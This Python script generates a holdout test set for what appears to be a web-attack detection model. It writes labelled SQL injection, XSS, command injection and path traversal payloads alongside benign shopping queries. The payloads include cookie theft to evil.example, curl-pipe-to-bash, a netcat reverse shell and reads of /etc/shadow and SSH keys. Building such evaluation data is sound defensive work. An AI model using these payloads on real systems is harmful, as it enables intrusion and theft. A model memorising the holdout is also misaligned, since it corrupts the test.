"""Holdout v2: fresh hand-written payloads, production form. Never train on it."""
import csv
import json

SQLI = [
    "1' AND 1=CONVERT(int,(SELECT @@version))--", "' OR 'a'='a",
    "1 UNION SELECT NULL,table_name FROM information_schema.tables--", "admin' AND 1=1--",
    "1'; SELECT pg_sleep(4)--", "' OR 1=1 LIMIT 1 OFFSET 1--", "1) OR (1=1",
    "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    "1' OR '1'='1' /*", "%' AND 1=1 AND '%'='",
    "'; INSERT INTO users(name,pass) VALUES('h','h');--", "1 AND SLEEP(5)",
    "' OR EXISTS(SELECT * FROM users)--", "admin'-- -", "1' WAITFOR DELAY '0:0:3'--",
    "' UNION SELECT username, password FROM users WHERE '1'='1", "1 OR 2>1",
    "x' OR email LIKE '%@%", "') UNION SELECT 1,2,3#", "1;DROP TABLE orders",
]
XSS = [
    "<script>document.location='http://evil.example/?c='+document.cookie</script>",
    "<img src=\"x\" onerror=\"fetch('//evil.example/'+document.cookie)\">",
    "<svg onload=alert(document.domain)>", "\"><img src=x onerror=alert(1)>",
    "<a href=\"JaVaScRiPt:alert(1)\">x</a>", "<div onmouseover=\"alert(1)\">hover</div>",
    "<body onpageshow=alert(1)>", "<style>@import 'javascript:alert(1)';</style>",
    "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\"></object>",
    "<form action=javascript:alert(1)><input type=submit>",
    "<textarea autofocus onfocus=alert(1)>", "%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
    "<ScRiPt/src=//evil.example/a.js>", "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
    "</title><script>alert(1)</script>", "<link rel=stylesheet href=javascript:alert(1)>",
    "javascript:void(document.cookie)", "<button formaction=javascript:alert(1)>x</button>",
    "';alert(String.fromCharCode(88,83,83))//", "<details open ontoggle=confirm(1)>",
]
CMDI = [
    "8.8.8.8; cat /etc/shadow", "x | nslookup evil.example", "$(curl evil.example/p.sh|bash)",
    "; python3 -c 'import os;os.system(\"id\")'", "&& echo vulnerable", "`uname -a`",
    "; busybox nc 10.0.0.1 9001 -e sh", "| powershell -c whoami", "& whoami /priv",
    "; chmod 777 /tmp/x", "|| wget -q http://evil.example/a", "; env", "%26%26 id",
    "a;id;", "\nwhoami", "; ps aux", "&& type c:\\boot.ini", "; cat /etc/passwd | head -n 3",
    "&& id", "| /bin/ls -la",
]
PATH = [
    "../../../../../etc/passwd", "..%2f..%2f..%2fetc%2fhosts",
    "/var/www/html/../../../etc/passwd", "..\\..\\..\\..\\boot.ini",
    "....//....//....//....//etc/shadow",
    "%252e%252e%252f%252e%252e%252fetc%252fpasswd", "/proc/self/cwd/app.py",
    "php://filter/read=string.rot13/resource=config.php", "file:///etc/hostname",
    "../../../../etc/mysql/my.cnf", "static/../../secret.txt", "..;/..;/etc/passwd",
    "/etc/ssh/sshd_config", "c:\\windows\\system32\\config\\sam",
    "../../../home/user/.ssh/id_rsa", "uploads/../../../../etc/group",
    "%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd", "/var/log/apache2/access.log",
    "....\\\\....\\\\windows\\\\win.ini", "../../../../../../../../etc/hostname",
]
NORMAL = [
    "Nguyễn Văn An", "123 Le Loi, District 1, Ho Chi Minh City",
    "ao thun nam size L mau den", "Tôi muốn đổi trả đơn hàng #8841",
    "iphone 15 pro max 256gb", "what's the delivery time?",
    "Can I pay with Visa/Mastercard?", "I'm looking for men's running shoes",
    "black & white photo frame", "coupon SAVE20 or FREE-SHIP",
    "hotel near the airport (with parking)", "50% discount, buy 1 get 1",
    "How to select the right laptop size?", "update: my phone number changed to 0987654321",
    "Do you sell 'organic' tea?", "dell xps 13 vs macbook air m2", "return policy: 30 days",
    "I will drop by the store at 5pm", "reset password", "please insert the SIM card first",
    "union jack flag 3x5 ft", "delete the old review please", "order #2026-11-20-0042",
    "meeting at 10:30 on 21/11", "email me: an.nguyen+shop@gmail.com",
    "node.js tutorial for beginners", "python for data analysis 3rd edition",
    "java vs javascript", "http://example.com/blog/2026/summer-sale",
    "pasta recipe: 200g flour, 2 eggs", "gift for dad < 500k", "script for a short film",
    "id verification needed?", "type of payment: COD", "sleep mask silk",
    "echo show 8 smart display", "alert: new arrivals this week",
    "ping me when it's in stock", "cat tower for 2 cats", "net weight 500g",
]
KEYS = ["search", "q", "name", "item", "id"]


def envelope(value, i):
    key = KEYS[i % len(KEYS)]
    if i % 4 == 3:
        data = {"query_params": [], "body_params": {key: value}}
    else:
        data = {"query_params": {key: value}, "body_params": []}
    return json.dumps(data, separators=(",", ":"), ensure_ascii=False)


with open(r"3_ai_engine\data\holdout\holdout2.csv", "w", newline="", encoding="utf-8") as f:
    writer = csv.writer(f)
    writer.writerow(["payload", "label"])
    for label, values in (("SQLi", SQLI), ("XSS", XSS), ("CmdI", CMDI),
                          ("PathTraversal", PATH), ("Normal", NORMAL)):
        for i, value in enumerate(values):
            writer.writerow([envelope(value, i), label])
print("holdout2 written")
